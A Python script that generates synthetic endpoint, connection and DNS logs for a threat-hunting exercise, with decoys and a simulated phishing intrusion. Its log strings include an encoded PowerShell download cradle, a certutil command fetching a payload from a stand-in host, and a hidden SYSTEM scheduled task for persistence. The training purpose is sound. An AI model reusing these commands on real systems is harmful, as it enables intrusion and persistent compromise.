#!/usr/bin/env python3
"""Generate the synthetic TH-200 Module 01 hunt telemetry.

DEFENSIVE / SYNTHETIC. This script fabricates benign, representative telemetry so a
learner can practise the hunt loop. It ships no malware and contacts no network.
All internal addresses are RFC1918; all "external" addresses are RFC5737 TEST-NET;
all domains are RFC 2606 reserved names. Re-running with the default seed reproduces
the committed logs in ../telemetry byte-for-byte.

Outputs (tab-separated, Zeek/Sysmon-style #fields headers):
  ../telemetry/process_creation.log   endpoint process-creation events (Sysmon EID 1 shape)
  ../telemetry/network_conn.log        network connection summaries (Zeek conn.log shape)
  ../telemetry/dns.log                 DNS queries (Zeek dns.log shape)

Usage:
  python3 -I gen_telemetry.py [--seed N] [--outdir DIR]

Tested with CPython 3.12.7 (standard library only).
"""
import argparse
import os
import random
from datetime import datetime, timedelta, timezone

# --- fixed scenario constants (an analyst can read these as "ground truth") ------
BASE = datetime(2026, 11, 18, 13, 0, 0, tzinfo=timezone.utc)  # hunt window start

# Hosts (RFC1918). jsmith's workstation is "patient zero".
PZ = "10.10.20.52"          # WIN-JSMITH, user corp\\jsmith
WS = {                       # other, well-behaved workstations
    "10.10.20.41": ("WIN-ALOPEZ", "corp\\alopez"),
    "10.10.20.47": ("WIN-RPATEL", "corp\\rpatel"),
    "10.10.20.60": ("WIN-ADMIN01", "corp\\svc_helpdesk"),
}
PZ_HOST, PZ_USER = "WIN-JSMITH", "corp\\jsmith"
DC = "10.10.20.5"           # domain controller
RESOLVER = "10.10.20.10"    # internal DNS resolver

# "External" (RFC5737 TEST-NET). Nothing here resolves or routes.
C2 = "198.51.100.77"        # adversary command-and-control
STAGER = "203.0.113.42"     # payload download host
NTP = "203.0.113.11"        # benign NTP peer
CDN = "198.51.100.200"      # benign CDN (chatty but legitimate)
UPDATE = "198.51.100.150"   # benign OS/software update host


def iso(ts):
    return ts.strftime("%Y-%m-%dT%H:%M:%SZ")


def uid(rng):
    return "C" + "".join(rng.choice("0123456789abcdefghijklmnopqrstuvwxyz") for _ in range(12))


def gen_process(rng):
    """Return a list of process-creation rows (dicts), unsorted."""
    rows = []

    def add(ts, host, user, pid, ppid, parent_image, image, cmd):
        rows.append(dict(ts=ts, host=host, user=user, pid=pid, ppid=ppid,
                         parent_image=parent_image, image=image, command_line=cmd))

    # ---------------- NOISE: normal activity across all hosts -------------------
    benign_browsers = [
        (r"C:\Windows\explorer.exe", r"C:\Program Files\Google\Chrome\Application\chrome.exe",
         r"chrome.exe --no-startup-window"),
        (r"C:\Program Files\Google\Chrome\Application\chrome.exe",
         r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"chrome.exe --type=renderer"),
        (r"C:\Windows\explorer.exe", r"C:\Program Files\Microsoft\Teams\current\Teams.exe", r"Teams.exe"),
        (r"C:\Windows\System32\services.exe", r"C:\Windows\System32\svchost.exe",
         r"svchost.exe -k netsvcs -p"),
        (r"C:\Windows\explorer.exe", r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
         r"OUTLOOK.EXE /recycle"),
        (r"C:\Windows\explorer.exe", r"C:\Windows\System32\notepad.exe", r"notepad.exe agenda.txt"),
    ]
    # Decoy #1: a BENIGN scheduled-task registration (GoogleUpdate) — looks like persistence.
    benign_schtasks = (r"C:\Windows\System32\svchost.exe", r"C:\Windows\System32\schtasks.exe",
                       r'schtasks.exe /create /tn "GoogleUpdateTaskMachineCore" /tr '
                       r'"C:\Program Files\Google\Update\GoogleUpdate.exe /c" /sc hourly /ru SYSTEM')
    # Decoy #2: a BENIGN admin PowerShell on another host — defeats "powershell == evil".
    benign_ps = (r"C:\Windows\explorer.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                 r"powershell.exe -NoProfile -Command Get-Service | Where-Object Status -eq Running")

    pid = 2000
    for ip, (host, user) in WS.items():
        t = BASE + timedelta(seconds=rng.randint(0, 120))
        for _ in range(rng.randint(6, 9)):
            parent, image, cmd = rng.choice(benign_browsers)
            pid += rng.randint(1, 9)
            add(iso(t), host, user, pid, rng.randint(500, 1500), parent, image, cmd)
            t += timedelta(seconds=rng.randint(20, 400))
    # benign scheduled task on the helpdesk box, benign PS on alopez box
    add(iso(BASE + timedelta(seconds=95)), "WIN-ADMIN01", "corp\\svc_helpdesk", 2611, 812,
        *benign_schtasks[0:1], benign_schtasks[1], benign_schtasks[2])
    add(iso(BASE + timedelta(seconds=240)), "WIN-ALOPEZ", "corp\\alopez", 2655, 980,
        benign_ps[0], benign_ps[1], benign_ps[2])

    # also some benign activity on patient zero BEFORE the intrusion (realistic baseline)
    t = BASE + timedelta(seconds=30)
    for _ in range(4):
        parent, image, cmd = rng.choice(benign_browsers)
        pid += rng.randint(1, 9)
        add(iso(t), PZ_HOST, PZ_USER, pid, rng.randint(500, 1500), parent, image, cmd)
        t += timedelta(seconds=rng.randint(30, 180))

    # ---------------- SIGNAL: the intrusion chain on patient zero ---------------
    OUTLOOK = r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"
    WINWORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    POWERSHELL = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    CMD = r"C:\Windows\System32\cmd.exe"
    SCHTASKS = r"C:\Windows\System32\schtasks.exe"
    WHOAMI = r"C:\Windows\System32\whoami.exe"
    NET = r"C:\Windows\System32\net.exe"

    t = BASE + timedelta(minutes=12, seconds=4)        # 13:12:04
    # 1) user opens the phishing attachment: Outlook -> Word  (looks normal in isolation)
    add(iso(t), PZ_HOST, PZ_USER, 5120, 5008, OUTLOOK, WINWORD,
        r'WINWORD.EXE /n "C:\Users\jsmith\Downloads\Invoice_41887.doc"')
    # 2) macro spawns PowerShell: THE anomaly (Office app is parent of a shell) -- T1059.001
    t += timedelta(seconds=9)                           # 13:12:13
    add(iso(t), PZ_HOST, PZ_USER, 5180, 5120, WINWORD, POWERSHELL,
        r"powershell.exe -nop -w hidden -enc "
        r"SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUA"
        r"bgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAApAA==")
    # 3) PowerShell -> cmd downloading a second stage -- T1105
    t += timedelta(seconds=3)                           # 13:12:16
    add(iso(t), PZ_HOST, PZ_USER, 5204, 5180, POWERSHELL, CMD,
        r'cmd.exe /c certutil -urlcache -split -f http://203.0.113.42/update/health.bin '
        r'%TEMP%\health.bin')
    # 4) persistence: scheduled task that re-launches the implant -- T1053.005
    t += timedelta(seconds=5)                           # 13:12:21
    add(iso(t), PZ_HOST, PZ_USER, 5240, 5180, POWERSHELL, SCHTASKS,
        r'schtasks.exe /create /tn "UpdateHealthCheck" /tr '
        r'"powershell -nop -w hidden -f %TEMP%\health.bin" /sc minute /mo 1 /ru SYSTEM')
    # 5) discovery: who am I, am I privileged, who are the admins -- T1033 / T1087.002
    t += timedelta(seconds=7)                           # 13:12:28
    add(iso(t), PZ_HOST, PZ_USER, 5262, 5180, POWERSHELL, WHOAMI, r"whoami /groups")
    t += timedelta(seconds=4)
    add(iso(t), PZ_HOST, PZ_USER, 5270, 5180, POWERSHELL, NET,
        r'net.exe group "Domain Admins" /domain')

    rows.sort(key=lambda r: r["ts"])
    return rows


def gen_network(rng):
    """Return (conn_rows, dns_rows)."""
    conn, dns = [], []

    def c(ts, orig, orig_p, resp, resp_p, proto, service, dur, ob, rb, state):
        conn.append(dict(ts=ts, uid=uid(rng), orig_h=orig, orig_p=orig_p, resp_h=resp,
                         resp_p=resp_p, proto=proto, service=service, duration=dur,
                         orig_bytes=ob, resp_bytes=rb, conn_state=state))

    def d(ts, orig, query, qtype, answer):
        dns.append(dict(ts=ts, uid=uid(rng), orig_h=orig, resp_h=RESOLVER,
                        query=query, qtype=qtype, answer=answer))

    # ---- NOISE: NTP (periodic but KNOWN), CDN browsing (chatty), updates --------
    t = BASE
    for _ in range(18):            # NTP every ~64s, tiny, low jitter -> benign periodicity
        for ip in list(WS) + [PZ]:
            c(iso(t), ip, 123, NTP, 123, "udp", "ntp", 0.001, 48, 48, "SF")
        t += timedelta(seconds=64 + rng.uniform(-0.5, 0.5))
    # normal HTTPS browsing: high jitter, varied byte volumes, varied destinations
    for ip in list(WS) + [PZ]:
        t = BASE + timedelta(seconds=rng.randint(0, 60))
        for _ in range(rng.randint(8, 14)):
            c(iso(t), ip, rng.randint(49152, 65000), CDN, 443, "tcp", "ssl",
              round(rng.uniform(0.3, 12.0), 3), rng.randint(600, 4000),
              rng.randint(20000, 400000), "SF")
            t += timedelta(seconds=rng.randint(5, 220))
    # OS update check-ins (a few hosts, large download, irregular)
    for ip in ("10.10.20.41", "10.10.20.60", PZ):
        c(iso(BASE + timedelta(seconds=rng.randint(100, 900))), ip,
          rng.randint(49152, 65000), UPDATE, 443, "tcp", "ssl",
          round(rng.uniform(3, 30), 3), rng.randint(2000, 9000),
          rng.randint(5_000_000, 40_000_000), "SF")

    # benign DNS
    benign_domains = ["teams.example.com", "www.example.com", "cdn.example.net",
                      "update.example.com", "mail.example.org"]
    for ip in list(WS) + [PZ]:
        for _ in range(rng.randint(3, 6)):
            dom = rng.choice(benign_domains)
            d(iso(BASE + timedelta(seconds=rng.randint(0, 1000))), ip, dom, "A",
              rng.choice([f"{CDN}", f"{UPDATE}", "198.51.100.33"]))

    # ---- SIGNAL: patient-zero intrusion traffic --------------------------------
    # DNS lookup of the C2 domain right before the beacon starts (13:12:16)
    dl = BASE + timedelta(minutes=12, seconds=16)
    d(iso(dl), PZ, "cdn-health-check.example", "A", C2)
    # the certutil download from the stager (one big inbound transfer) -- T1105
    c(iso(BASE + timedelta(minutes=12, seconds=17)), PZ, 51022, STAGER, 80, "tcp",
      "http", 2.183, 412, 1_048_576, "SF")
    # the C2 BEACON: every ~60s, LOW jitter, small + roughly symmetric bytes -- T1071.001
    tb = BASE + timedelta(minutes=12, seconds=30)
    for _ in range(24):
        c(iso(tb), PZ, rng.randint(49152, 65000), C2, 443, "tcp", "ssl",
          round(rng.uniform(0.15, 0.40), 3), rng.randint(280, 340),
          rng.randint(300, 420), "SF")
        tb += timedelta(seconds=60 + rng.uniform(-1.5, 1.5))   # ~60s, cv ~ 0.02

    conn.sort(key=lambda r: r["ts"])
    dns.sort(key=lambda r: r["ts"])
    return conn, dns


def write_tsv(path, fields, rows, pathname):
    with open(path, "w", newline="\n") as f:
        f.write("#separator \\x09\n")
        f.write(f"#path\t{pathname}\n")
        f.write("#fields\t" + "\t".join(fields) + "\n")
        for r in rows:
            f.write("\t".join(str(r[k]) for k in fields) + "\n")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--seed", type=int, default=200)
    ap.add_argument("--outdir", default=os.path.join(os.path.dirname(__file__), "..", "telemetry"))
    a = ap.parse_args()
    rng = random.Random(a.seed)
    outdir = os.path.abspath(a.outdir)
    os.makedirs(outdir, exist_ok=True)

    proc = gen_process(rng)
    conn, dns = gen_network(rng)

    write_tsv(os.path.join(outdir, "process_creation.log"),
              ["ts", "host", "user", "pid", "ppid", "parent_image", "image", "command_line"],
              proc, "process_creation")
    write_tsv(os.path.join(outdir, "network_conn.log"),
              ["ts", "uid", "orig_h", "orig_p", "resp_h", "resp_p", "proto", "service",
               "duration", "orig_bytes", "resp_bytes", "conn_state"],
              conn, "conn")
    write_tsv(os.path.join(outdir, "dns.log"),
              ["ts", "uid", "orig_h", "resp_h", "query", "qtype", "answer"],
              dns, "dns")
    print(f"wrote {len(proc)} process, {len(conn)} conn, {len(dns)} dns rows to {outdir}")


if __name__ == "__main__":
    main()
